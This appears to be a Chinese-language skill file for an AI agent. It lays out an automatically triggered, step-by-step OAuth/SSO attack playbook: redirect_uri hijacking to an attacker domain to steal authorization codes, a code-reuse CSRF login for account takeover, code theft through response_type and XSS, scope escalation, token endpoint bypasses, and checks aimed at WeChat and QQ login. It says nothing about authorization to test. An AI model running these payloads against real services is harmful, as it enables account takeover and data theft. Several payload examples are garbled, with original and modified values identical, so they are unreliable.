---
skill: oauth-oidc-misconfiguration
name: oauth-sso-attack-skill
description: OAuth 2.0/SSO攻击专项 v1.0 — redirect_uri劫持5法+state缺失+code复用+scope升级+response_type滥用(CVE-2024-52289/Open Response Type)+CSRF登录+PKCE绕过
metadata:
  type: reference
  originSessionId: e9177636-c531-438a-b82e-578696ecd050
---

# oauth-sso-attack v1.0 — OAuth 2.0 / SSO 全攻击面

## 触发条件（任一满足即启动）
- HTML/JS含 `oauth` `sso` `redirect_uri` `client_id` `example.com`
- URL参数含 `code=` `state=` `access_token=`
- 页面有"微信登录""QQ登录""统一认证"按钮

## 攻击矩阵（8步，顺序执行）

### Step 1: 抓授权请求 → 拆解参数
```
Burp抓 GET /authorize 或 /oauth/authorize →
  提取: client_id / redirect_uri / state / response_type / scope / nonce
```

### Step 2: redirect_uri 劫持（5种绕过法）

```
# ① 完全无校验 → 改到攻击者域名
redirect_uri=https://example.com → 302到attacker.com拿到code?

# ② 子域名绕过 → 注册同级子域名
原: redirect_uri=https://example.com/callback
改: redirect_uri=https://example.com/callback

# ③ RegEx通配符绕过 (CVE-2024-52289 authentik模式)
原: redirect_uri=https://example.com
改: redirect_uri=https://example.com  # .匹配了a!

# ④ URL解析差异
redirect_uri=https://[REDACTED-EMAIL]
redirect_uri=https://example.com/../attacker
redirect_uri=https://example.com%example.com

# ⑤ 双redirect_uri参数污染
redirect_uri=https://example.com&redirect_uri=https://example.com
```

### Step 3: state参数测试
```
完全删除state → 能否完成OAuth流程? (无CSRF保护)
固定state=test123 → 跨用户复用 (state不随机)
修改state → 回调时state不匹配 → 是否报错/拒绝?
```

### Step 4: code复用 + CSRF登录
```
① 攻击者用自己的账号走完OAuth → 拿到code
② 在code被消耗前停止 → 构造恶意链接:
   https://example.com/callback?code=ATTACKER_CODE&state=missing
③ 受害者点击 → 受害者的session绑定攻击者的OAuth身份
④ 攻击者用自己账号登录 → 看到受害者的数据
```

### Step 5: response_type滥用 (Open Response Type, Salt Security 2024)
```
原: response_type=code
改: response_type=code,token → code出现在URL fragment而非query
    → 应用不消耗code → code长期有效
    → 同源XSS读取window.location.href → 窃取code → 持久化账户接管
```

### Step 6: scope升级
```
scope=openid → scope=openid+profile+email+phone+address
scope=user → scope=admin / scope=superuser
```

### Step 7: token端点攻击
```
POST /token:
  删client_secret → 仍返回token?
  改grant_type=authorization_code → grant_type=password → 密码模式绕过
  改grant_type=client_credentials → 客户端模式
  给不存在的redirect_uri → 看是否返回token (redirect_uri二次校验缺失)
```

### Step 8: 登出+token失效验证
```
OAuth登出 → 旧access_token重放 → 是否仍有效?
OAuth登出 → 旧refresh_token刷新 → 是否仍成功?
```

## 微信/QQ/微博专项

```
微信OAuth (example.com):
  - 提取appid → 测试网页授权域名是否可伪造
  - 回调URL是否强制HTTPS
  - JS-SDK签名: 获取jsapi_ticket → 测试签名算法是否可预测

QQ互联:
  - access_token是否泄露在Referer头
  - redirect_uri是否接受HTTP

统一认证/OIDC:
  - discovery端点: /.well-known/openid-configuration
  - 测试nonce参数是否强制
  - id_token是否验证aud( audience)
```

## 验收标准

| 信号 | 判定 |
|------|------|
| redirect_uri改为attacker.com → 302 | ✅ OAuth劫持 |
| 删state → 流程正常完成 | ✅ CSRF可攻击 |
| 复用code → 第二次仍返回token | ✅ code未失效 |
| 改scope → 返回更多字段 | ✅ scope升级 |
| response_type=code,token → code在fragment | ✅ Open Response Type |
| 删client_secret → 仍返回token | ✅ token端点无认证 |

Related: [[red-team-persona]], [[login-flow-full-chain-skill]], [[cors-jwt-oauth-enhanced]], [[cross-domain-session-reuse-skill]]
